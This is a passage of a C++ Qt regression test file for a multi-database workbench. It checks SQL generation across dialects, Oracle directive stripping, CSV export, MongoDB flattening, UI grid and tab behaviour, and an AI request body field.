        QCOMPARE(spyDb.executedSql, QStringList({QStringLiteral("SET search_path TO \"analytics\"")}));
    }
}

void WorkbenchRegressionTest::testSprintQFeatures() {
    // Q1 (#16188): Workspace tab user@connection prefix formatting
    {
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QStringLiteral("readonly"), true),
                 QStringLiteral("readonly@prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QStringLiteral("readonly"), false),
                 QStringLiteral("prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("readonly@prod-db"), QStringLiteral("readonly"), true),
                 QStringLiteral("readonly@prod-db"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatConnectionPrefixLabel(
                     QStringLiteral("prod-db"), QString(), true),
                 QStringLiteral("prod-db"));
    }

    // Q2 (#7026): Stronger whole-row & header selection contrast + header highlightSections
    {
        QWidget dummyLight;
        quesail::ui::applyTheme(&dummyLight, quesail::ui::ThemeMode::Light);
        QVERIFY(dummyLight.styleSheet().contains(QStringLiteral("#8cbcff")));
        QVERIFY(dummyLight.styleSheet().contains(QStringLiteral("QHeaderView::section:checked")));

        QWidget dummyDark;
        quesail::ui::applyTheme(&dummyDark, quesail::ui::ThemeMode::Dark);
        QVERIFY(dummyDark.styleSheet().contains(QStringLiteral("QHeaderView::section:checked")));

        quesail::ui::ObjectGrid grid;
        ResultModel model;
        grid.setModel(&model);
        configureResultGrid(&grid);
        QVERIFY(grid.verticalHeader()->highlightSections());
        QVERIFY(grid.horizontalHeader()->highlightSections());
    }

    // Q3 (#2101): DataPane table SELECT query generation across dialects and filter expressions
    {
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("app_db");
        tbl.schema = QStringLiteral("public");
        tbl.name = tbl.object = QStringLiteral("users");

        const QString pgSql = quesail::buildTableSelectQuerySql(quesail::DatabaseKind::PostgreSQL, tbl, {}, 100);
        QVERIFY(pgSql.contains(QStringLiteral("SELECT * FROM")));
        QVERIFY(pgSql.endsWith(QStringLiteral("LIMIT 100")));

        const QString filteredSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::MySQL, tbl, QStringLiteral("active = 1"), 50);
        QVERIFY(filteredSql.contains(QStringLiteral("WHERE (active = 1)")));
        QVERIFY(filteredSql.endsWith(QStringLiteral("LIMIT 50")));

        const QString mssqlSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::SQLServer, tbl, {}, 25);
        QVERIFY(mssqlSql.startsWith(QStringLiteral("SELECT TOP (25) * FROM")));

        const QString oraSql = quesail::buildTableSelectQuerySql(
            quesail::DatabaseKind::Oracle, tbl, {}, 100);
        QVERIFY(oraSql.endsWith(QStringLiteral("FETCH FIRST 100 ROWS ONLY")));
    }

    // Q4 (#9387): DDL format / raw toggle in Definition QueryPane without dirty state
    {
        quesail::ConnectionProfile pgProfile;
        pgProfile.id = QStringLiteral("pg-ddl-test");
        pgProfile.name = QStringLiteral("PG DDL");
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        QueryPane pane({pgProfile}, quesail::WorkspaceTabKind::Definition);
        pane.setConnectionCapabilities(quesail::DatabaseKind::PostgreSQL, false);

        auto *fmtBtn = pane.findChild<QToolButton *>(QStringLiteral("formatDefinitionDdl"));
        QVERIFY(fmtBtn);
        QVERIFY(!fmtBtn->isHidden());
        QVERIFY(fmtBtn->isCheckable());

        const QString rawDdl = QStringLiteral("CREATE TABLE t (id INT PRIMARY KEY, name VARCHAR(50));");
        pane.editor->setPlainText(rawDdl);
        pane.editor->document()->setModified(false);

        fmtBtn->setChecked(true);
        QVERIFY(!pane.editor->document()->isModified());
        QVERIFY(pane.editor->toPlainText().contains(QLatin1Char('\n')));

        fmtBtn->setChecked(false);
        QCOMPARE(pane.editor->toPlainText(), rawDdl);
        QVERIFY(!pane.editor->document()->isModified());
    }

    // Q5 (#4150): Snippet placeholder expansion and Tab-stop progression in SqlEditor
    {
        const QString snippet = QStringLiteral("SELECT ${2:col} FROM ${1:users} WHERE id = $0;");
        const auto exp = quesail::expandSnippetPlaceholders(snippet);
        QCOMPARE(exp.text, QStringLiteral("SELECT col FROM users WHERE id = ;"));
        QCOMPARE(exp.tabStops.size(), 3);
        QCOMPARE(exp.tabStops.at(0).index, 1);
        QCOMPARE(exp.text.mid(exp.tabStops.at(0).start, exp.tabStops.at(0).length), QStringLiteral("users"));
        QCOMPARE(exp.tabStops.at(1).index, 2);
        QCOMPARE(exp.text.mid(exp.tabStops.at(1).start, exp.tabStops.at(1).length), QStringLiteral("col"));
        QCOMPARE(exp.tabStops.at(2).index, 0);
        QCOMPARE(exp.tabStops.at(2).length, 0);

        SqlEditor editor;
        QVERIFY(editor.insertSnippetWithPlaceholders(snippet));
        QCOMPARE(editor.textCursor().selectedText(), QStringLiteral("users"));
        QVERIFY(editor.advanceSnippetTabStop());
        QCOMPARE(editor.textCursor().selectedText(), QStringLiteral("col"));
        QVERIFY(editor.advanceSnippetTabStop());
        QVERIFY(!editor.textCursor().hasSelection());
        QCOMPARE(editor.textCursor().position(), exp.tabStops.at(2).start);
        QVERIFY(!editor.advanceSnippetTabStop());
    }

    // Q6 (#6007): Redis browser selectAllLoadedKeys skips prefix folder headers
    {
        quesail::ConnectionProfile redisProfile;
        redisProfile.id = QStringLiteral("redis-sel-test");
        redisProfile.name = QStringLiteral("Redis");
        redisProfile.driver = quesail::DatabaseKind::Redis;
        quesail::QueryService service;
        RedisBrowserPane pane(redisProfile, service, [&] { return redisProfile; }, {}, nullptr);

        auto *tree = pane.findChild<QTreeWidget *>(QStringLiteral("redisKeyResults"));
        QVERIFY(tree);
        auto *folder = new QTreeWidgetItem(tree, {QStringLiteral("session:")});
        folder->setData(0, Qt::UserRole + 1, QByteArray("session:"));
        auto *key1 = new QTreeWidgetItem(folder, {QStringLiteral("1")});
        key1->setData(0, Qt::UserRole, QByteArray("session:1"));
        auto *key2 = new QTreeWidgetItem(folder, {QStringLiteral("2")});
        key2->setData(0, Qt::UserRole, QByteArray("session:2"));

        pane.selectAllLoadedKeys();
        QVERIFY(!folder->isSelected());
        QVERIFY(key1->isSelected());
        QVERIFY(key2->isSelected());
    }
}

void WorkbenchRegressionTest::testSprintQBugFixesAndRegressions() {
    // Q7 (#16665): Strip Oracle / SQL*Plus directives while preserving line numbers & string/comment literals
    {
        const QString script = QStringLiteral(
            "SET DEFINE OFF;\n"
            "PROMPT 开始更新表结构\n"
            "REM 忽略注释行\n"
            "SELECT 'PROMPT inside literal' FROM dual;\n"
            "/* PROMPT inside block comment */\n"
            "SELECT 1 FROM dual;");
        QStringList prompts;
        const QString cleaned = quesail::stripOracleSqlPlusDirectives(script, &prompts);
        QCOMPARE(cleaned.count(QLatin1Char('\n')), script.count(QLatin1Char('\n')));
        QCOMPARE(prompts, QStringList({QStringLiteral("开始更新表结构")}));
        QVERIFY(!cleaned.contains(QStringLiteral("SET DEFINE OFF")));
        QVERIFY(!cleaned.contains(QStringLiteral("REM 忽略注释行")));
        QVERIFY(cleaned.contains(QStringLiteral("'PROMPT inside literal'")));
        QVERIFY(cleaned.contains(QStringLiteral("/* PROMPT inside block comment */")));
    }

    // Q8 (#16661): Oracle SDO_GEOMETRY / object column safe projection
    {
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("MDSYS.SDO_GEOMETRY")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("SDO_GEOMETRY")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("XMLTYPE")));
        QVERIFY(quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("ANYDATA")));
        QVERIFY(!quesail::isOracleUnsupportedObjectColumnType(QStringLiteral("VARCHAR2(64)")));

        quesail::TableColumn geomCol;
        geomCol.name = QStringLiteral("SHAPE");
        geomCol.type = QStringLiteral("MDSYS.SDO_GEOMETRY");
        QCOMPARE(quesail::oracleSafeSelectColumnExpression(geomCol, quesail::DatabaseKind::Oracle),
                 QStringLiteral("CASE WHEN \"SHAPE\" IS NULL THEN NULL ELSE '<MDSYS.SDO_GEOMETRY>' END AS \"SHAPE\""));

        quesail::TableColumn textCol;
        textCol.name = QStringLiteral("NAME");
        textCol.type = QStringLiteral("VARCHAR2(64)");
        QCOMPARE(quesail::oracleSafeSelectColumnExpression(textCol, quesail::DatabaseKind::Oracle),
                 QStringLiteral("\"NAME\""));
    }

    // Q9 (#16745): MongoDB table view unions fields across heterogeneous documents
    {
        quesail::QueryResult raw;
        raw.columns = {QStringLiteral("文档")};
        raw.columnTypes = {QStringLiteral("Extended JSON")};
        raw.rows = {
            {QStringLiteral(R"({"_id":"1","a":"x"})")},
            {QStringLiteral(R"({"_id":"2","b":42})")},
            {QStringLiteral(R"({"_id":"3","a":"y","nested":{"k":1},"extra":true})")},
        };
        const quesail::QueryResult flat = quesail::flattenMongoResultTable(raw);
        QCOMPARE(flat.columns, QStringList({QStringLiteral("_id"), QStringLiteral("a"),
                                            QStringLiteral("b"), QStringLiteral("extra"), QStringLiteral("nested")}));
        QCOMPARE(flat.rows.size(), 3);
        QCOMPARE(flat.rows.at(0).at(0).toString(), QStringLiteral("1"));
        QVERIFY(!flat.rows.at(0).at(2).isValid()); // sparse "b" missing in row 0
        QCOMPARE(flat.rows.at(1).at(2).toInt(), 42);
        QCOMPARE(flat.rows.at(2).at(3).toBool(), true);
        QCOMPARE(flat.rows.at(2).at(4).toString(), QStringLiteral("{\"k\":1}"));
    }

    // Q10a (#16707): HttpJsonTransport preserves HTTPS SNI & Host header over proxy / SSH tunnel
    {
        quesail::ConnectionProfile nacos;
        nacos.driver = quesail::DatabaseKind::Nacos;
        nacos.tls = true;
        nacos.host = QStringLiteral("nacos.example.com");
        nacos.port = 443;
        nacos.transportHost = QStringLiteral("127.0.0.1");
        nacos.transportPort = 18443;
        quesail::native::HttpJsonTransport transport(nacos);
        QCOMPARE(transport.peerVerifyName(), QStringLiteral("nacos.example.com"));
        QCOMPARE(transport.hostHeader(), QByteArray("nacos.example.com"));

        nacos.port = 8443;
        quesail::native::HttpJsonTransport customPortTransport(nacos);
        QCOMPARE(customPortTransport.peerVerifyName(), QStringLiteral("nacos.example.com"));
        QCOMPARE(customPortTransport.hostHeader(), QByteArray("nacos.example.com:8443"));
    }

    // Q10b (#16649): Dameng / Oracle unqualified Ctrl+Click resolution falls back to diagnosticSchema_
    {
        SqlEditor editor;
        editor.setDiagnosticContext(quesail::DatabaseKind::Dameng, {}, QStringLiteral("HR"));
        editor.setPlainText(QStringLiteral("SELECT * FROM EMPLOYEES\nSELECT * FROM \"SYSDBA\".\"ORDERS\""));

        QString schemaOut, objectOut;
        const int empPos = editor.toPlainText().indexOf(QStringLiteral("EMPLOYEES")) + 2;
        QVERIFY(editor.resolveNavigationTarget(empPos, schemaOut, objectOut));
        QCOMPARE(schemaOut, QStringLiteral("HR"));
        QCOMPARE(objectOut, QStringLiteral("EMPLOYEES"));

        const int ordPos = editor.toPlainText().indexOf(QStringLiteral("ORDERS")) + 2;
        QVERIFY(editor.resolveNavigationTarget(ordPos, schemaOut, objectOut));
        QCOMPARE(schemaOut, QStringLiteral("SYSDBA"));
        QCOMPARE(objectOut, QStringLiteral("ORDERS"));
    }
}

void WorkbenchRegressionTest::testSprintRFeatures() {
    // R1 (#16284): Configurable CSV NULL text (default blank, custom NULL / \N)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("note")};
        res.rows = {
            {1, QStringLiteral("alice"), QVariant()},
            {2, QVariant(), QStringLiteral("ok")},
        };
        const quesail::TaskContext ctx{quesail::cancellation(), {}};

        const QString defaultCsvPath = dir.filePath(QStringLiteral("default.csv"));
        quesail::exportResultFile(defaultCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx);
        QFile defaultFile(defaultCsvPath);
        QVERIFY(defaultFile.open(QIODevice::ReadOnly));
        const QString defaultText = QString::fromUtf8(defaultFile.readAll());
        QVERIFY(defaultText.contains(QStringLiteral("\"1\",\"alice\",\r\n")));
        QVERIFY(defaultText.contains(QStringLiteral("\"2\",,\"ok\"\r\n")));
        QVERIFY(!defaultText.contains(QStringLiteral("\\N")));

        const QString nullWordCsvPath = dir.filePath(QStringLiteral("nullword.csv"));
        quesail::ExportOptions nullOpts;
        nullOpts.csvNullText = QStringLiteral("NULL");
        quesail::exportResultFile(nullWordCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx, {}, false, {}, nullOpts);
        QFile nullWordFile(nullWordCsvPath);
        QVERIFY(nullWordFile.open(QIODevice::ReadOnly));
        const QString nullWordText = QString::fromUtf8(nullWordFile.readAll());
        QVERIFY(nullWordText.contains(QStringLiteral("\"1\",\"alice\",\"NULL\"\r\n")));
        QVERIFY(nullWordText.contains(QStringLiteral("\"2\",\"NULL\",\"ok\"\r\n")));

        const QString pgCopyCsvPath = dir.filePath(QStringLiteral("pgcopy.csv"));
        quesail::ExportOptions backslashNOpts;
        backslashNOpts.csvNullText = QStringLiteral("\\N");
        quesail::exportResultFile(pgCopyCsvPath, res, quesail::ResultExportFormat::Csv,
                                  quesail::DatabaseKind::PostgreSQL, {}, ctx, {}, false, {}, backslashNOpts);
        QFile pgCopyFile(pgCopyCsvPath);
        QVERIFY(pgCopyFile.open(QIODevice::ReadOnly));
        const QString pgCopyText = QString::fromUtf8(pgCopyFile.readAll());
        QVERIFY(pgCopyText.contains(QStringLiteral("\"1\",\"alice\",\"\\N\"\r\n")));
    }

    // R2 (#16228): Overflowed QTabBar horizontal wheel scrolling without switching selection
    {
        QTabBar bar;
        bar.setExpanding(false);
        bar.setUsesScrollButtons(true);
        for (int i = 0; i < 16; ++i)
            bar.addTab(QStringLiteral("Result_Tab_Long_Name_%1").arg(i));
        bar.setCurrentIndex(0);
        bar.resize(220, 32);
        bar.show();
        QApplication::processEvents();

        const int initialFirstTabLeft = bar.tabRect(0).left();
        QWheelEvent scrollRight(
            QPointF(60, 16), QPointF(60, 16), QPoint(0, 0), QPoint(0, -120),
            Qt::NoButton, Qt::NoModifier, Qt::NoScrollPhase, false);
        QVERIFY(quesail::ui::handleTabBarWheelEvent(&bar, &scrollRight));
        QCOMPARE(bar.currentIndex(), 0);
        QVERIFY(bar.tabRect(0).left() <= initialFirstTabLeft);

        QTabBar compactBar;
        compactBar.setUsesScrollButtons(true);
        compactBar.addTab(QStringLiteral("A"));
        compactBar.addTab(QStringLiteral("B"));
        compactBar.resize(400, 32);
        compactBar.show();
        QApplication::processEvents();
        QWheelEvent noOverflow(
            QPointF(20, 16), QPointF(20, 16), QPoint(0, 0), QPoint(0, -120),
            Qt::NoButton, Qt::NoModifier, Qt::NoScrollPhase, false);
        QVERIFY(!quesail::ui::handleTabBarWheelEvent(&compactBar, &noOverflow));
    }

    // R3 (#7349): Import wizard Upsert / Update-by-PK SQL preview + SQLite live Upsert verification
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("email")};
        const QStringList pkCols{QStringLiteral("id")};
        const QList<QStringList> rows{{QStringLiteral("1"), QStringLiteral("Alice"), QStringLiteral("a@example.com")}};

        const QString mysqlUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("users"),
            cols, rows, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(mysqlUpsert.contains(QStringLiteral("ON DUPLICATE KEY UPDATE")));
        QVERIFY(mysqlUpsert.contains(QStringLiteral("`name` = VALUES(`name`)")));
        QVERIFY(mysqlUpsert.contains(QStringLiteral("`email` = VALUES(`email`)")));

        const QString pgUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(pgUpsert.contains(QStringLiteral("ON CONFLICT (\"id\") DO UPDATE SET")));
        QVERIFY(pgUpsert.contains(QStringLiteral("\"name\" = EXCLUDED.\"name\"")));

        const QString sqlitePkOnly = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, QStringLiteral("main"), QStringLiteral("tags"),
            pkCols, {{QStringLiteral("42")}}, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        QVERIFY(sqlitePkOnly.contains(QStringLiteral("ON CONFLICT (\"id\") DO NOTHING")));

        const QString missingPk = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, {});
        QVERIFY(missingPk.contains(QStringLiteral("未检测到已映射的主键列")));

        QTemporaryDir sqliteDir;
        QVERIFY(sqliteDir.isValid());
        quesail::ConnectionProfile sqliteProfile;
        sqliteProfile.driver = quesail::DatabaseKind::SQLite;
        sqliteProfile.database = sqliteDir.filePath(QStringLiteral("upsert.sqlite"));
        {
            QFile initFile(sqliteProfile.database);
            QVERIFY(initFile.open(QIODevice::WriteOnly));
            initFile.close();
        }
        auto db = quesail::connectDatabase(sqliteProfile);
        const auto cancel = quesail::cancellation();
        QVERIFY(db->execute(QStringLiteral("CREATE TABLE \"users\" (\"id\" INTEGER PRIMARY KEY, \"name\" TEXT, \"email\" TEXT)"),
                            {1, 1024 * 1024, 65536}, cancel).error.isEmpty());
        QVERIFY(db->execute(QStringLiteral("INSERT INTO \"users\" (\"id\", \"name\", \"email\") VALUES (1, 'Old', 'old@example.com')"),
                            {1, 1024 * 1024, 65536}, cancel).error.isEmpty());
        const QString liveUpsert = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, QString{}, QStringLiteral("users"),
            cols, {{QStringLiteral("1"), QStringLiteral("NewAlice"), QStringLiteral("new@example.com")},
                   {QStringLiteral("2"), QStringLiteral("Bob"), QStringLiteral("bob@example.com")}},
            true, false, 10,
            ImportWizardDialog::ImportConflictMode::UpsertByPrimaryKey, pkCols);
        for (const QString &stmt : liveUpsert.split(QLatin1Char('\n'), Qt::SkipEmptyParts)) {
            const auto r = db->execute(stmt, {1, 1024 * 1024, 65536}, cancel);
            QVERIFY2(r.error.isEmpty(), qPrintable(r.error));
        }
        const auto checkRes = db->execute(QStringLiteral("SELECT \"id\", \"name\", \"email\" FROM \"users\" ORDER BY \"id\""),
                                          {10, 1024 * 1024, 65536}, cancel);
        QVERIFY2(checkRes.error.isEmpty(), qPrintable(checkRes.error));
        QCOMPARE(checkRes.rows.size(), 2);
        QCOMPARE(checkRes.rows.at(0).at(1).toString(), QStringLiteral("NewAlice"));
        QCOMPARE(checkRes.rows.at(1).at(1).toString(), QStringLiteral("Bob"));
    }

    // R4 (#11114): EstimatedPlan SVG, HTML, and PNG exports
    {
        quesail::EstimatedPlan plan;
        plan.driver = quesail::DatabaseKind::PostgreSQL;
        plan.format = QStringLiteral("postgres-json");
        plan.complete = true;
        quesail::EstimatedPlanNode root;
        root.operation = QStringLiteral("Hash Join");
        root.rows = 120.0;
        root.totalCost = 42.5;
        root.children = {1};
        quesail::EstimatedPlanNode scan;
        scan.operation = QStringLiteral("Index Scan");
        scan.object = QStringLiteral("orders");
        scan.index = QStringLiteral("idx_orders_user");
        scan.rows = 12.0;
        scan.totalCost = 8.4;
        plan.nodes = {root, scan};
        plan.roots = {0};

        const QByteArray svg = quesail::estimatedPlanSvg(plan);
        QVERIFY(svg.contains("<svg "));
        QVERIFY(svg.contains("Hash Join"));
        QVERIFY(svg.contains("Index Scan"));

        const QByteArray html = quesail::estimatedPlanHtml(plan);
        QVERIFY(html.contains("<!DOCTYPE html>"));
        QVERIFY(html.contains("<svg "));
        QVERIFY(html.contains("idx_orders_user"));

        const QByteArray png = EstimatedPlanView::renderPlanPng(plan);
        QVERIFY(png.startsWith(QByteArray::fromHex("89504e470d0a1a0a")));
    }

    // R5 (#15856): OceanBase Oracle / Oracle partition metadata query + TablePane partition tab
    {
        const QString sql = quesail::oceanBaseOraclePartitionMetadataSql(
            QStringLiteral("'SYSDBA'"), QStringLiteral("'ORDERS_PART'"));
        QVERIFY(sql.contains(QStringLiteral("ALL_TAB_PARTITIONS")));
        QVERIFY(sql.contains(QStringLiteral("ALL_PART_TABLES")));
        QVERIFY(sql.contains(QStringLiteral("PARTITIONING_TYPE")));
        QVERIFY(sql.contains(QStringLiteral("SUBPARTITIONING_TYPE")));
        QVERIFY(sql.contains(QStringLiteral("HIGH_VALUE")));

        quesail::ConnectionProfile obProfile;
        obProfile.id = QStringLiteral("ob-oracle-1");
        obProfile.driver = quesail::DatabaseKind::OceanBaseOracle;
        quesail::CatalogNode tblNode;
        tblNode.kind = QStringLiteral("table");
        tblNode.schema = QStringLiteral("SALES");
        tblNode.object = QStringLiteral("ORDERS_PART");
        TablePane pane(obProfile, tblNode, true);
        auto *partPage = pane.findChild<QWidget *>(QStringLiteral("tablePartitionsPage"));
        auto *sections = pane.findChild<QTabWidget *>(QStringLiteral("tableDesignSections"));
        QVERIFY(partPage);
        QVERIFY(sections);

        quesail::TableDefinition def;
        def.node = tblNode;
        def.exists = true;
        def.detailsLoaded = true;
        def.columns = {quesail::TableColumn{QStringLiteral("ID"), QStringLiteral("ID"), QStringLiteral("NUMBER(18)")}};
        def.partitions = {
            {QStringLiteral("P2025"), QStringLiteral("RANGE"), QStringLiteral("NONE"), QStringLiteral("2026-01-01"), QStringLiteral("USERS"), 1024, 1},
            {QStringLiteral("P2026"), QStringLiteral("RANGE"), QStringLiteral("NONE"), QStringLiteral("MAXVALUE"), QStringLiteral("USERS"), 256, 2}
        };
        pane.acceptDefinition(def);
        const int partTabIdx = sections->indexOf(partPage);
        QVERIFY(partTabIdx >= 0);
        QVERIFY(sections->isTabVisible(partTabIdx));
        auto *partGrid = pane.findChild<QTableView *>(QStringLiteral("tablePartitionsGrid"));
        QVERIFY(partGrid);
        QVERIFY(partGrid->model());
        QCOMPARE(partGrid->model()->rowCount(), 2);
        QCOMPARE(partGrid->model()->data(partGrid->model()->index(0, 0)).toString(), QStringLiteral("P2025"));

        def.partitions.clear();
        pane.acceptDefinition(def);
        QVERIFY(!sections->isTabVisible(partTabIdx));
    }

    // R6 (#9232): OpenAI Responses API emits prompt_cache_key when provided
    {
        quesail::AiModelRequest req;
        req.api = quesail::AiApi::OpenAiResponses;
        req.model = QStringLiteral("gpt-5");
        req.stream = true;
        const QJsonArray msgs{QJsonObject{{QStringLiteral("role"), QStringLiteral("user")},
                                          {QStringLiteral("content"), QStringLiteral("hi")}}};

        const QJsonObject withoutKey = quesail::aiProviderBody(req, msgs, {});
        QVERIFY(!withoutKey.contains(QStringLiteral("prompt_cache_key")));

        req.promptCacheKey = QStringLiteral("quesail-session-abc123");
        const QJsonObject withKey = quesail::aiProviderBody(req, msgs, {});
        QCOMPARE(withKey.value(QStringLiteral("prompt_cache_key")).toString(),
                 QStringLiteral("quesail-session-abc123"));
    }
}

void WorkbenchRegressionTest::testSprintRBugFixesAndRegressions() {
    // R7 (#15897): Suppress auto-completion after single letter + space
    {
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("a "), 2));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("SELECT * FROM users t "), 22));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("  "), 2));
        QVERIFY(SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("SELECT "), 7));
        QVERIFY(SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral(" "), QStringLiteral("t1 "), 3));
        QVERIFY(!SqlEditor::shouldAutoTriggerCompletionOnSpace(
            QStringLiteral("a"), QStringLiteral("SELECT a"), 8));
    }

    // R8 (#16074): PgBouncer logical database alias preserved over backend reported physical DB
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::PostgreSQL;
        p.database = QStringLiteral("current");
        QCOMPARE(quesail::effectivePostgresDatabaseName(p, QStringLiteral("prod_shard_01")),
                 QStringLiteral("current"));

        quesail::ConnectionProfile unconfigured;
        unconfigured.driver = quesail::DatabaseKind::PostgreSQL;
        QCOMPARE(quesail::effectivePostgresDatabaseName(unconfigured, QStringLiteral("postgres")),
                 QStringLiteral("postgres"));

        quesail::CatalogNode conn;
        conn.kind = QStringLiteral("connection");
        quesail::CatalogNode realDb = conn;
        realDb.kind = QStringLiteral("database");
        realDb.name = realDb.database = QStringLiteral("prod_shard_01");
        QVector<quesail::CatalogNode> listed{realDb};
        quesail::ensureConfiguredPostgresDatabaseListed(p, conn, listed);
        QCOMPARE(listed.size(), 2);
        QCOMPARE(listed.first().name, QStringLiteral("current"));
        QCOMPARE(listed.first().database, QStringLiteral("current"));

        quesail::ensureConfiguredPostgresDatabaseListed(p, conn, listed);
        QCOMPARE(listed.size(), 2);
    }

    // R9 (#16503): Kafka broker endpoint formatting for consumer group lag Leader IP display
    {
        QCOMPARE(quesail::formatKafkaBrokerEndpoint(QStringLiteral("10.0.12.8"), 9092, 1),
                 QStringLiteral("10.0.12.8:9092"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint(QStringLiteral("kafka-01.internal"), 0, 2),
                 QStringLiteral("kafka-01.internal"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint({}, -1, 3),
                 QStringLiteral("broker#3"));
        QCOMPARE(quesail::formatKafkaBrokerEndpoint({}, -1, -1), QString{});
    }

    // R10 (#16107): Persist MQTT subscribed topics per connection
    {
        const QString profileId = QStringLiteral("test-sprint-r-mqtt-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] {
            quesail::saveMqttTopics(profileId, {});
        });

        QVERIFY(quesail::loadSavedMqttTopics(profileId).isEmpty());
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("alerts/#")));
        QVERIFY(quesail::addSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QVERIFY(!quesail::addSavedMqttTopic(profileId, QStringLiteral("$share/group/topic")));
        QVERIFY(!quesail::addSavedMqttTopic(profileId, QStringLiteral("bad/#/level")));

        const QStringList loaded = quesail::loadSavedMqttTopics(profileId);
        QCOMPARE(loaded, (QStringList{QStringLiteral("sensors/+/temp"), QStringLiteral("alerts/#")}));

        QVERIFY(quesail::removeSavedMqttTopic(profileId, QStringLiteral("sensors/+/temp")));
        QCOMPARE(quesail::loadSavedMqttTopics(profileId), (QStringList{QStringLiteral("alerts/#")}));
    }

    // R11 (#15819): Grid column drag reorder is NOT auto-saved; explicit save/reset works
    {
        const QString tableKey = QStringLiteral("test-sprint-r-grid-") +
            QUuid::createUuid().toString(QUuid::Id128);
        const auto cleanup = qScopeGuard([&] {
            QSettings s;
            s.remove(QStringLiteral("grid/columnOrder/") + tableKey);
        });

        QTableView grid;
        QStandardItemModel model(1, 3);
        model.setHorizontalHeaderLabels({QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")});
        grid.setModel(&model);
        grid.horizontalHeader()->setSectionsMovable(true);

        // Simulate user dragging "created_at" (logical 2) to visual position 0 without saving
        grid.horizontalHeader()->moveSection(grid.horizontalHeader()->visualIndex(2), 0);
        QCOMPARE(quesail::ui::currentGridColumnOrder(grid),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));
        QVERIFY(quesail::ui::loadSavedGridColumnOrder(tableKey).isEmpty());

        // Reopening on another grid should keep default logical order until explicitly saved
        QTableView freshGrid;
        freshGrid.setModel(&model);
        freshGrid.horizontalHeader()->setSectionsMovable(true);
        QVERIFY(!quesail::ui::applySavedGridColumnOrder(freshGrid, tableKey));
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")}));

        // Explicit save + reopen restores custom order; reset clears storage and restores logical order
        quesail::ui::saveGridColumnOrder(grid, tableKey);
        QCOMPARE(quesail::ui::loadSavedGridColumnOrder(tableKey),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));
        QVERIFY(quesail::ui::applySavedGridColumnOrder(freshGrid, tableKey));
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("created_at"), QStringLiteral("id"), QStringLiteral("name")}));

        quesail::ui::resetGridColumnOrder(freshGrid, tableKey);
        QVERIFY(quesail::ui::loadSavedGridColumnOrder(tableKey).isEmpty());
        QCOMPARE(quesail::ui::currentGridColumnOrder(freshGrid),
                 (QStringList{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("created_at")}));
    }

    // R12 (#16291): ShenTong (Oscar) schema, tables folder, and table import support
    {
        QVERIFY(quesail::supportsTableAction(quesail::DatabaseKind::Oscar, quesail::TableAction::ImportCsv));

        const auto schemaActions = quesail::nodeActions(
            QStringLiteral("schema"), true, quesail::DatabaseKind::Oscar);
        QVERIFY(schemaActions.contains(quesail::NodeAction::ImportTable));
